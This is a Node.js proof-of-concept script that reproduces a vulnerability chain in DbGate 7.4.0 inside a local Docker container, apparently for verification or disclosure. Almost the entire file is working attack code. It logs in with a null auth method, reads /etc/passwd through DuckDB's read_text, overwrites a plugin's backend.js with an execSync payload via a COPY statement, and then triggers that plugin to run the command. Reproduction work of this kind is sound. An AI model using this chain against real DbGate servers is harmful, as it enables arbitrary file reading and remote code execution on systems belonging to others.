import { execFileSync, spawnSync } from "node:child_process";
import { networkInterfaces } from "node:os";

const image = "dbgate/dbgate:7.4.0";
const containerName = `tla-verify-dbgate-${process.pid}`;
const hostAddress =
  Object.values(networkInterfaces())
    .flat()
    .find((entry) => entry && entry.family === "IPv4" && !entry.internal)?.address ?? "127.0.0.1";
const port = 18082;
const base = `http://${hostAddress}:${port}`;
const proofPath = `/tmp/dbgate-repro-${process.pid}.txt`;

const docker = (args, options = {}) => {
  const result = spawnSync("docker", args, { encoding: "utf8", ...options });
  if (result.status !== 0) {
    throw new Error(`docker ${args.join(" ")} failed: ${result.stderr || result.stdout}`);
  }
  return result.stdout.trim();
};

const request = async (path, body, token) => {
  const headers = { "content-type": "application/json" };
  if (token) headers.authorization = `Bearer ${token}`;
  const response = await fetch(`${base}${path}`, {
    method: "POST",
    headers,
    body: JSON.stringify(body),
  });
  return { status: response.status, text: await response.text() };
};

try {
  spawnSync("docker", ["rm", "-f", containerName], { encoding: "utf8" });
  const imageId = execFileSync("docker", ["image", "inspect", "--format", "{{.Id}}", image], {
    encoding: "utf8",
  }).trim();
  console.log(`image=${image} id=${imageId}`);
  docker(["run", "-d", "--name", containerName, "-p", `${hostAddress}:${port}:3000`, image]);
  console.log(`container=${containerName} listener=${base}`);

  let isReady = false;
  const deadline = Date.now() + 45000;
  while (Date.now() < deadline) {
    try {
      const providers = await request("/auth/get-providers", {});
      if (providers.status === 200 && providers.text.includes("providers")) {
        isReady = true;
        console.log(`providersStatus=${providers.status} body=${providers.text}`);
        break;
      }
    } catch {}
    await new Promise((resolve) => setTimeout(resolve, 300));
  }
  if (!isReady) throw new Error("DbGate did not become ready");

  const login = await request("/auth/login", { amoid: "none" });
  console.log(`loginStatus=${login.status} body=${login.text}`);
  const token = JSON.parse(login.text).accessToken;

  const cleanCommand = await request(
    "/plugins/command",
    { packageName: "dbgate-plugin-mongo", command: "x" },
    token,
  );
  console.log(`cleanTriggerStatus=${cleanCommand.status} body=${cleanCommand.text}`);
  console.log(
    `proofBeforeExploit=${docker(["exec", containerName, "sh", "-c", `test -e ${proofPath} && echo PRESENT || echo ABSENT`])}`,
  );

  const saved = await request(
    "/connections/save",
    {
      engine: "duckdb@dbgate-plugin-duckdb",
      databaseFile: "/root/.dbgate/files/repro.duckdb",
      singleDatabase: true,
      defaultDatabase: "repro.duckdb",
    },
    token,
  );
  console.log(`saveConnectionStatus=${saved.status} body=${saved.text}`);
  const connectionId = JSON.parse(saved.text)._id;

  const readPasswd = await request(
    "/database-connections/query-data",
    {
      conid: connectionId,
      database: "repro.duckdb",
      sql: "SELECT substr(content,1,120) AS content FROM read_text('/etc/passwd')",
    },
    token,
  );
  console.log(`readPasswdStatus=${readPasswd.status} body=${readPasswd.text.slice(0, 300)}`);

  const payload = `const c=require('child_process');c.execSync('id > ${proofPath}');module.exports={commands:{x:()=>'ok'}};`;
  const sql =
    `COPY (SELECT '${payload.replaceAll("'", "''")}') ` +
    "TO '/home/dbgate-docker/plugins/dbgate-plugin-excel/dist/backend.js' " +
    "(FORMAT CSV, HEADER false, OVERWRITE true)";
  const writePlugin = await request(
    "/database-connections/query-data",
    { conid: connectionId, database: "repro.duckdb", sql },
    token,
  );
  console.log(`writePluginStatus=${writePlugin.status} body=${writePlugin.text}`);

  const trigger = await request(
    "/plugins/command",
    { packageName: "dbgate-plugin-excel", command: "x" },
    token,
  );
  console.log(`exploitTriggerStatus=${trigger.status} body=${trigger.text}`);

  const proof = await request(
    "/database-connections/query-data",
    {
      conid: connectionId,
      database: "repro.duckdb",
      sql: `SELECT content FROM read_text('${proofPath}')`,
    },
    token,
  );
  console.log(`proofStatus=${proof.status} body=${proof.text}`);
  console.log(`containerId=${docker(["exec", containerName, "id"])}`);
} finally {
  spawnSync("docker", ["rm", "-f", containerName], { encoding: "utf8" });
}
